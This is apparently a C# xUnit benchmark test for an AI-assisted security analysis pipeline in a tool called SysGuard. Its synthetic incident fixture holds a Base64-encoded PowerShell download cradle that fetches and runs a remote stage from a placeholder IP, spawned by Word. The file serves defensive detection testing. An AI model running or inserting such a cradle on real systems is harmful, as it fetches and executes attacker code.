using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Security.Cryptography;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using Microsoft.EntityFrameworkCore;
using Xunit;
using Xunit.Abstractions;
using SysGuard.Backend.Controllers;
using SysGuard.Backend.Data;
using SysGuard.Backend.Data.Entities;
using SysGuard.Backend.Services.Ai;

namespace SysGuard.Tests;

/// <summary>
/// Benchmarks SysGuard's local AI pipeline overhead (context assembly, sanitization,
/// JSON validation, hallucination stripping, and security quality enforcement).
/// Separated under Category=Benchmark (never counted as security unit test passes).
/// For live Qwen3 8B Ollama inference latency/VRAM/RAM benchmarks, run scripts/Benchmark-Qwen3-Ollama.ps1
/// after installing Ollama and manually pulling qwen3:8b.
/// </summary>
[Trait("Category", "Benchmark")]
public class AiModelBenchmarkTests
{
    private readonly ITestOutputHelper _output;

    public AiModelBenchmarkTests(ITestOutputHelper output) => _output = output;

    private sealed class DeterministicQwen3JsonStub : IAiInferenceProvider
    {
        public string ProviderName => "Ollama (Stubbed Benchmark Pipeline)";

        public Task<AiProviderHealth> CheckHealthAsync(string endpointUrl, string configuredModel, int timeoutSeconds, CancellationToken ct = default)
            => Task.FromResult(new AiProviderHealth(true, ProviderName, endpointUrl, configuredModel, true, new List<string> { configuredModel }, null, "Ready", EndpointReachable: true, InferenceHealthCheckPassed: true));

        public Task<AiProviderResponse> GenerateStructuredJsonAsync(AiProviderRequest request, CancellationToken ct = default)
        {
            string payload = """
            {
              "explanation": "Elevated PowerShell executed a Base64-encoded download cradle spawned by winword.exe.",
              "correlationNarrative": "Incident INC_BENCH_001 correlates directly with LOLBIN_ALERT EVT_BENCH_001 within 60 seconds.",
              "aiHypotheses": [
                {"hypothesis": "Likely malicious Office macro launching encoded PowerShell stager.", "confidence": "High", "citedEvidenceIds": ["INC_BENCH_001", "EVT_BENCH_001"]}
              ],
              "unverifiedPossibilities": ["Could be an authorized IT macro test if initiated by an administrator."],
              "mitreAnalysis": [
                {"techniqueId": "T1059.001", "techniqueName": "PowerShell", "tactic": "Execution", "rationale": "Encoded PowerShell command line detected.", "confidence": "High", "citedEvidenceIds": ["INC_BENCH_001", "EVT_BENCH_001"]},
                {"techniqueId": "T1204.002", "techniqueName": "Malicious File", "tactic": "Execution", "rationale": "Spawned by winword.exe parent process.", "confidence": "Medium", "citedEvidenceIds": ["INC_BENCH_001"]}
              ],
              "falsePositiveAssessment": {
                "likelihood": "Low",
                "rationale": "Encoded download cradle spawned by Microsoft Word is high-risk.",
                "benignExplanations": ["Internal red-team simulation"],
                "confirmingChecks": ["Inspect source Word document", "Verify parent user session"],
                "citedEvidenceIds": ["INC_BENCH_001"]
              },
              "timelineNotes": [
                {"evidenceId": "INC_BENCH_001", "note": "Initial elevated PowerShell spawn from winword.exe"},
                {"evidenceId": "EVT_BENCH_001", "note": "LOLBin detector flagged encoded payload"}
              ],
              "recommendedSteps": [
                {"priority": "Immediate", "category": "Investigate", "action": "Inspect decoded PowerShell command and parent Word file", "rationale": "Confirm malicious intent before containment", "citedEvidenceIds": ["INC_BENCH_001", "EVT_BENCH_001"]},
                {"priority": "High", "category": "Contain (Manual)", "action": "Manually terminate or isolate offending process in Process Explorer if unauthorized", "rationale": "Requires explicit human authorization", "citedEvidenceIds": ["INC_BENCH_001"]}
              ]
            }
            """;
            return Task.FromResult(new AiProviderResponse(true, payload, null, null, 0, ProviderName, request.Model));
        }
    }

    [Fact]
    public async Task Benchmark_SysGuardAiPipelineOverhead_LatencyMemoryJsonValidityAndQuality()
    {
        string tempDir = Path.Combine(Path.GetTempPath(), $"sysguard_aibench_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempDir);
        string dbPath = Path.Combine(tempDir, "bench.db");
        string anchorPath = Path.Combine(tempDir, "anchor.manifest");
        byte[] hmacKey = new byte[32];
        byte[] mediaKey = new byte[32];
        RandomNumberGenerator.Fill(hmacKey);
        RandomNumberGenerator.Fill(mediaKey);

        try
        {
            var opts = new DbContextOptionsBuilder<SysGuardDbContext>().UseSqlite($"Data Source={dbPath}").Options;
            await using var db = new SysGuardDbContext(opts);
            db.Database.EnsureCreated();

            string encoded = Convert.ToBase64String(Encoding.Unicode.GetBytes("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.1/stage')"));
            var inc = new IncidentRecord
            {
                Id = "INC_BENCH_001",
                ProcessName = "powershell.exe",
                Pid = 6100,
                ParentPid = 4100,
                ParentProcessName = "winword.exe",
                ExecutablePath = @"C:\Synthetic\powershell.exe",
                CommandLine = $"powershell.exe -NoP -enc {encoded}",
                Sha256Hash = new string('d', 64),
                ElevationType = "FullAdmin",
                Timestamp = DateTime.UtcNow.AddSeconds(-30)
            };
            await VaultController.SignAndAnchorIncidentAsync(db, inc, anchorPath, hmacKey, encryptMetadata: true, overrideMediaKey: mediaKey);
            db.SecurityEvents.Add(new SecurityEventRecord
            {
                Id = "EVT_BENCH_001",
                EventType = "LOLBIN_ALERT",
                Severity = "Critical",
                SourceModule = "ProcessMonitorService",
                IncidentId = "INC_BENCH_001",
                DetailsJson = "{\"rule\":\"PS_ENCODED\",\"synthetic\":true}",
                Timestamp = DateTime.UtcNow
            });
            await db.SaveChangesAsync();

            var analyst = new AiSecurityAnalystService(new DeterministicQwen3JsonStub());
            const int iterations = 25;
            var latenciesMs = new List<double>(iterations);
            int validJsonCount = 0;
            int qualityPassCount = 0;

            GC.Collect();
            GC.WaitForPendingFinalizers();
            GC.Collect();
            long memBeforeBytes = GC.GetTotalMemory(true);
            double wsBeforeMb = Process.GetCurrentProcess().WorkingSet64 / (1024.0 * 1024.0);

            for (int i = 0; i < iterations; i++)
            {
                var sw = Stopwatch.StartNew();
                var res = await analyst.AnalyzeAsync(db, new AiAnalyzeRequest("INC_BENCH_001", IncludeLiveContext: false), overrideMediaKey: mediaKey);
                sw.Stop();
                latenciesMs.Add(sw.Elapsed.TotalMilliseconds);

                if (res.AiGenerated && res.Validation.ResponseValidated) validJsonCount++;
                bool qualityOk =
                    res.VerifiedFacts.Count > 0 &&
                    res.DetectionEngineFindings.Count > 0 &&
                    res.AiHypotheses.Count > 0 &&
                    res.UnverifiedPossibilities.Count > 0 &&
                    res.MitreAnalysis.Any(m => m.TechniqueId == "T1059.001") &&
                    res.FalsePositiveAssessment != null &&
                    res.Validation.StrippedHallucinatedRefs.Count == 0 &&
                    res.RecommendedSteps.All(s => s.RequiresHumanAuthorization && !s.AutomatedExecutionPermitted);
                if (qualityOk) qualityPassCount++;
            }

            long memAfterBytes = GC.GetTotalMemory(false);
            double wsAfterMb = Process.GetCurrentProcess().WorkingSet64 / (1024.0 * 1024.0);
            latenciesMs.Sort();

            double avgMs = latenciesMs.Average();
            double p95Ms = latenciesMs[(int)Math.Ceiling(iterations * 0.95) - 1];
            double managedDeltaMb = (memAfterBytes - memBeforeBytes) / (1024.0 * 1024.0);

            _output.WriteLine($"[AI Pipeline Benchmark | Default Model: {OllamaInferenceProvider.DefaultModel} | Iterations: {iterations}]");
            _output.WriteLine($"Pipeline Latency (excl. Ollama GPU/CPU inference): min={latenciesMs.First():F2}ms avg={avgMs:F2}ms p95={p95Ms:F2}ms max={latenciesMs.Last():F2}ms");
            _output.WriteLine($"Memory: ManagedDelta={managedDeltaMb:F2} MB | ProcessWorkingSetBefore={wsBeforeMb:F2} MB -> After={wsAfterMb:F2} MB");
            _output.WriteLine($"JSON Validity Rate: {validJsonCount}/{iterations} ({100.0 * validJsonCount / iterations:F1}%)");
            _output.WriteLine($"Security Quality Criteria Rate: {qualityPassCount}/{iterations} ({100.0 * qualityPassCount / iterations:F1}%)");

            Assert.Equal(iterations, validJsonCount);
            Assert.Equal(iterations, qualityPassCount);
        }
        finally
        {
            try
            {
                Microsoft.Data.Sqlite.SqliteConnection.ClearAllPools();
                if (Directory.Exists(tempDir)) Directory.Delete(tempDir, recursive: true);
            }
            catch { }
        }
    }
}
